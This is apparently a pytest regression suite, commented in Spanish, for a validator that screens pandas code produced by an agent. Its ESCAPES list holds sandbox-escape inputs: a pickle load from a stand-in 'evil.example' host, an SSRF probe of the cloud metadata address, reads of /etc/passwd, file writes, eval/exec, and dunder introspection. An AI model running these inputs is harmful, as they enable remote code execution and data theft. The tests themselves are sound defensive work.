"""Pruebas de la política de seguridad del código generado.

Cada vector de esta lista **se ejecutaba** con la implementación anterior
basada en lista negra. Son pruebas de regresión: si alguna vuelve a pasar el
validador, es una vulnerabilidad, no un fallo de estilo.
"""

from __future__ import annotations

import pytest

from agent.code_policy import CodePolicyError, validate_code

# --------------------------------------------------------------------------- #
# Vectores que deben quedar bloqueados
# --------------------------------------------------------------------------- #

ESCAPES = {
    # Ejecución remota de código: read_pickle deserializa y ejecuta __reduce__.
    "read_pickle": "result_df = pd.read_pickle('http://evil.example/x.pkl')",
    "read_html_ssrf": "result_df = pd.read_html('http://169.254.169.254/latest/meta-data/')[0]",
    "read_sql": "result_df = pd.read_sql('SELECT 1', 'sqlite:///db')",
    "read_csv_local": "result_df = pd.read_csv('/etc/passwd')",
    # Escritura arbitraria de ficheros.
    "to_csv": "df.to_csv('/tmp/robado.csv')\nresult_df = df",
    "to_pickle": "df.to_pickle('/tmp/x.pkl')\nresult_df = df",
    "to_excel": "df.to_excel('x.xlsx')\nresult_df = df",
    "to_clipboard": "df.to_clipboard()\nresult_df = df",
    "np_save": "np.save('x.npy', df.values)\nresult_df = df",
    "np_fromfile": "result_df = pd.DataFrame(np.fromfile('secreto.bin'))",
    # Evaluación dinámica.
    "df_eval": "result_df = df.eval('a * 2').to_frame()",
    "pd_eval": "result_df = pd.DataFrame({'x': [pd.eval('1+1')]})",
    "df_query": "result_df = df.query('unidades > 1')",
    "builtin_eval": "result_df = eval('df')",
    "builtin_exec": "exec('x=1')\nresult_df = df",
    "compile": "result_df = compile('1', '<s>', 'eval')",
    # Introspección hacia los globals del intérprete.
    "dunder_class": "result_df = pd.DataFrame({'x': [df.__class__]})",
    "dunder_subclasses": "result_df = pd.DataFrame({'x': [().__class__.__bases__[0].__subclasses__()]})",
    "dunder_globals": "result_df = pd.DataFrame({'x': [df.sum.__globals__]})",
    "getattr": "result_df = getattr(pd, 'read_' + 'pickle')('x')",
    "vars": "result_df = pd.DataFrame(vars())",
    # Acceso al sistema.
    "import_os": "import os\nresult_df = df",
    "from_import": "from os import system\nresult_df = df",
    "open": "f = open('/etc/passwd')\nresult_df = df",
    "input": "result_df = pd.DataFrame({'x': [input()]})",
    # Denegación de servicio.
    "while_true": "while True:\n    pass\nresult_df = df",
    # Constructos que abren la puerta a lo anterior.
    "lambda": "result_df = df.apply(lambda r: r)",
    "def": "def f():\n    return 1\nresult_df = df",
    "class": "class X:\n    pass\nresult_df = df",
    "try_except": "try:\n    result_df = df\nexcept Exception:\n    result_df = df",
    "with": "with open('x') as f:\n    result_df = df",
    "private_name": "_x = 1\nresult_df = df",
    "set_option": "pd.set_option('display.max_rows', 10)\nresult_df = df",
}


@pytest.mark.parametrize("code", ESCAPES.values(), ids=list(ESCAPES))
def test_escape_vectors_are_rejected(code: str) -> None:
    with pytest.raises(CodePolicyError):
        validate_code(code)


# --------------------------------------------------------------------------- #
# Código legítimo que debe seguir funcionando
# --------------------------------------------------------------------------- #

LEGITIMATE = {
    "groupby": (
        "result_df = df.groupby('producto', as_index=False)['unidades'].sum()"
        ".sort_values('unidades', ascending=False).head(10)"
    ),
    "mascara_booleana": "mask = df['unidades'] > 10\nresult_df = df[mask]",
    "fechas": (
        "fechas = pd.to_datetime(df['fecha'])\n"
        "result_df = df[fechas.dt.month == 3].groupby('producto', as_index=False)['unidades'].sum()"
    ),
    "columna_derivada": (
        "tmp = df.copy()\n"
        "tmp['ingresos'] = tmp['unidades'] * tmp['precio_unitario']\n"
        "result_df = tmp.groupby('producto', as_index=False)['ingresos'].sum()"
    ),
    "pivot": "result_df = df.pivot_table(index='producto', values='unidades', aggfunc='sum').reset_index()",
    "numpy": "result_df = pd.DataFrame({'media': [np.mean(df['unidades'].to_numpy())]})",
    "comprension": "cols = [c for c in df.columns if c != 'fecha']\nresult_df = df[cols].head()",
    "bucle_for": "total = 0\nfor value in df['unidades']:\n    total = total + value\nresult_df = pd.DataFrame({'t': [total]})",
    "merge": "otro = df.head(5)\nresult_df = df.merge(otro, on='producto', how='inner')",
    "describe": "result_df = df.describe().reset_index()",
    "str_accessor": "result_df = df[df['producto'].str.contains('Mouse', na=False)]",
    "nlargest": "result_df = df.nlargest(5, 'unidades')",
    "apply_sin_lambda": "result_df = df[['unidades']].apply(sum).to_frame()",
    "to_frame_permitido": "result_df = df['unidades'].value_counts().to_frame()",
}


@pytest.mark.parametrize("code", LEGITIMATE.values(), ids=list(LEGITIMATE))
def test_legitimate_code_is_accepted(code: str) -> None:
    assert validate_code(code)


# --------------------------------------------------------------------------- #
# Reglas estructurales
# --------------------------------------------------------------------------- #


def test_requires_result_df() -> None:
    with pytest.raises(CodePolicyError, match="result_df"):
        validate_code("x = df.head()")


def test_rejects_empty_code() -> None:
    with pytest.raises(CodePolicyError):
        validate_code("   ")


def test_rejects_syntax_error() -> None:
    with pytest.raises(CodePolicyError, match="sintáctic"):
        validate_code("result_df = df[")


def test_rejects_too_many_lines() -> None:
    with pytest.raises(CodePolicyError, match="líneas"):
        validate_code("result_df = df\n" + "x = 1\n" * 200)


def test_strips_markdown_fences() -> None:
    fence = "`" * 3
    code = f"{fence}python\nresult_df = df.head()\n{fence}"
    assert validate_code(code) == "result_df = df.head()"


def test_unknown_variable_is_rejected() -> None:
    with pytest.raises(CodePolicyError, match="nombre no permitido"):
        validate_code("result_df = secretos")


def test_locally_assigned_variable_is_allowed() -> None:
    assert validate_code("tmp = df.head()\nresult_df = tmp")
